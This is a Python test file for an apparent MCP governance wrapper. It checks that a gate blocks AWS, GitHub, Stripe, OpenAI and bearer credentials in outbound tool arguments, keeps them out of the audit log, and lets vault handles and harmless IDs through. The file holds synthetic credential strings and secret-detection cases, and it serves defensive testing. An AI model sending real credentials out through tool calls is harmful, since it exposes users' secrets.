def test_gate5b_blocks_outbound_plaintext_credentials_without_leaking_to_audit(
    tmp_path: Path,
) -> None:
    """Gate 5B blocks raw AWS/GitHub/Stripe credentials in outbound tool args."""
    ws = tmp_path / "ws"
    ws.mkdir()
    policy_path = ws / "mcpgov.yaml"
    policy_path.write_text(
        yaml.safe_dump(
            {
                "schema_version": "0.4.0",
                "defaults": {"block_outbound_secrets": True},
                "servers": {
                    "prod-ops": {
                        "allow_tools": ["query"],
                        "read_only": False,
                    }
                },
            }
        ),
        encoding="utf-8",
    )
    prod_cmd = [sys.executable, "-m", "mcpgov._demo_server", "--role", "prod-ops"]
    aws_key = _SYNTH_AWS_KEY
    gh_tok = "ghp_" + "A1b2C3d4E5f6G7h8I9j0K1l2M3n4O5p6Q7r8"
    stripe_key = "sk_live_" + "1234567890abcdefghij1234"

    with _WrappedSubprocess(policy_path, "prod-ops", ws, prod_cmd) as sess:
        sess.rpc("initialize", {"capabilities": {}})
        ok_resp = sess.call_tool("query", {"sql": "SELECT 1"})
        assert ok_resp["result"]["isError"] is False

        for label, secret_val in (
            ("aws_access_key", aws_key),
            ("github_token", gh_tok),
            ("stripe_key", stripe_key),
        ):
            blocked = sess.call_tool("query", {"sql": f"SELECT '{secret_val}'"})
            assert blocked["result"]["isError"] is True
            txt = blocked["result"]["content"][0]["text"]
            assert "outbound_secret_blocked" in txt
            assert label in txt
            assert secret_val not in txt

    audit_path = ws / ".mcpgov" / "audit.jsonl"
    audit_text = audit_path.read_text(encoding="utf-8")
    assert aws_key not in audit_text
    assert gh_tok not in audit_text
    assert stripe_key not in audit_text
    ok, errs = verify_audit_jsonl(audit_path)
    assert ok, f"Audit verification failed: {errs}"


def test_gate5b_detector_allows_vault_handles_and_benign_identifiers() -> None:
    """Gate 5B must not block blind-vault handles or secret-looking identifiers."""
    from mcpgov.wrap import detect_outbound_secrets

    benign: list[object] = [
        {"headers": "Authorization: Bearer mcpgov://secret/PROD_TOKEN"},
        {"headers": {"Authorization": "Bearer mcpgov://secret/PROD_TOKEN"}},
        {"token": "mcpgov://secret/PROD_TOKEN"},
        {"ref": "sk-feature-refactor-login-page-v2"},
        {"id": "550e8400-e29b-41d4-a716-446655440000"},
        {"sha": "a94a8fe5ccb19ba61c4c0873d391e987982fbbd3"},
        {"text": "Set AWS_ACCESS_KEY_ID in your environment"},
    ]
    for args in benign:
        assert detect_outbound_secrets(args) == [], args

    malicious = {
        "aws_access_key": {"sql": f"SELECT '{_SYNTH_AWS_KEY}'"},
        "github_token": {"body": "ghp_" + "A1b2C3d4E5f6G7h8I9j0K1l2M3n4O5p6Q7r8"},
        "openai_key": {"k": "sk-proj-" + "a" * 48},
        "bearer_token": {"h": "Authorization: Bearer " + "x" * 32},
    }
    for kind, args in malicious.items():
        assert kind in detect_outbound_secrets(args), kind
